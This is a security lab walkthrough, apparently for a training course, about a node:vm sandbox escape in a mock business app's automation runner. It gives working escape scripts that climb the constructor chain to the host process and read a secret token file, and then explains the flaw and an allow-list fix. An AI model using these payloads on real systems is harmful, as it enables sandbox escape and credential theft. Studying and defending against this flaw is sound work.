# CI-05 · Automation scripts: `vm` is not a sandbox (multi-stage)

**Accounts:** `priya.raman` (operations, writes the automation) · `dana.okafor` (admin, approves it) ·
`marcus.lindqvist` (finance, records the payment that triggers it) · **Where:** Admin → Automations
(`/admin/automation`) · **Worker:** `automation-runner` (Node.js 22, `node:vm`)

Every script below was run against the worker's vulnerable and secure builds by
`services/worker-node/test/automation_script.test.js`.

## 1. Use the feature normally

Automations react to business events. Open **Admin → Automation** as `priya.raman`: the seeded
*Close collections case on payment* automation is active on `invoice.paid` and its script is made of the
same building blocks as this one:

```js
log(`Payment of ${record.amount} ${record.currency} received for ${record.invoice_number}`);
actions.tag('paid-in-full');
if (record.amount >= 10000) actions.notify('cfo', 'large-payment');
actions.notify('finance', 'payment-received');
actions.set('collection_status', 'closed');
```

Its run history shows what a run looks like, for example for a payment on `INV-2026-0123`:

```
Payment of 11414.40 GBP received for INV-2026-0123
action: set collection_status = closed
action: tag paid-in-full
```

## 2. The multi-stage flow

A script only runs when its event fires, and only once it is active:

1. **Write.** Sign in as `priya.raman`, open **Admin → Automation → New automation**, choose the
   `invoice.paid` trigger and create the draft with your script (or edit a draft at `/admin/automation/<id>`).
   The optional **Validate** button only compiles the script without running it, so any valid JavaScript
   passes.
2. **Request activation.** Still as Priya, request activation.
3. **Approve.** Sign in as `dana.okafor` and approve the automation at `/admin/automation/<id>`. It becomes
   active.
4. **Trigger.** Sign in as `marcus.lindqvist`, open an unpaid invoice (for example `INV-2026-0157`,
   `INV-2026-0142` or `INV-2026-0163`) and record a payment for the full balance. NexaFlow raises
   `invoice.paid`, and the jobs service runs every active automation for that event within a couple of
   seconds. Each invoice can be paid once; **Reset lab** restores the invoices.
5. **Read the result.** Back as Priya (or Dana), open the automation's run history at
   `/admin/automation/<id>/runs/<runId>`.

Each probe below means editing the script and taking it through approval and a payment again, so use them
sparingly. Only event-triggered runs count towards the lab.

## 3. Look at the context

```js
log(typeof process); log(String(log.constructor === Function)); log(typeof log.constructor('return process')())
```

The run log shows three lines:

```
undefined
false
object
```

* `typeof process` is `undefined`: the script has its own global object (a `vm` context), with no `process`.
* `log.constructor === Function` is `false`: `log` was created by the runner, so its constructor is the
  runner's `Function`, not the context's.
* A function built from the runner's `Function` runs in the runner's realm, where `process` exists.

## 4. Escape and read the node token

Save this script and take it through approval and a payment:

```js
const p = log.constructor.constructor('return process')();
log(p.mainModule.require('fs').readFileSync('/srv/worker/secrets/node-token', 'utf8'));
```

The run log contains the 32-hex-character node token, and the Academy marks the lab solved.

Any host-realm object works as the way out. These variants were run too:

```js
log(actions.tag.constructor('return process')().getBuiltinModule('fs').readFileSync('/srv/worker/secrets/node-token', 'utf8'))
```

```js
log(this.constructor.constructor('return process')().mainModule.require('fs').readFileSync('/srv/worker/secrets/node-token', 'utf8'))
```

## Why it works

`vulnerableRun()` calls

```js
vm.runInNewContext(script, { record, log, actions }, { timeout: 1000 })
```

`node:vm` creates a new global object, nothing more; Node's documentation says it is not a security
mechanism. The objects in the context object belong to the runner process, so `log.constructor` is the
runner's `Function`, and `Function('return process')()` returns the runner's real `process`, with
`require` and `fs` one step away. The one-second `timeout` stops endless loops inside the context, but it
is not isolation.

The script runs in a short-lived executor process inside an isolated container (uid 10001, read-only root,
no network, 5-second budget, killed with everything it started), which is why the escape reaches files in
the worker and nothing beyond it.

## 5. Try it against the patched build

Choose **Run against the patched build** in the Academy and repeat. The seeded automation produces exactly
the same log and actions, but the escape scripts are refused when saved
(**The script is not valid: unsupported statement (line 1).**) and a run of them fails with that message
and no actions.

The secure build parses scripts into a fixed list of allow-listed statements (`log()` with a string or a
template of `record` fields, `actions.tag()`, `actions.notify()`, `actions.set()` with literal arguments,
and `if (…)` over `record` fields) and dispatches each one to a built-in handler. No JavaScript is ever
executed. If an application genuinely needs user scripting, it has to run it in a real isolation boundary
(a separate container, microVM or WebAssembly runtime with no capabilities), never `vm` or `vm2`.
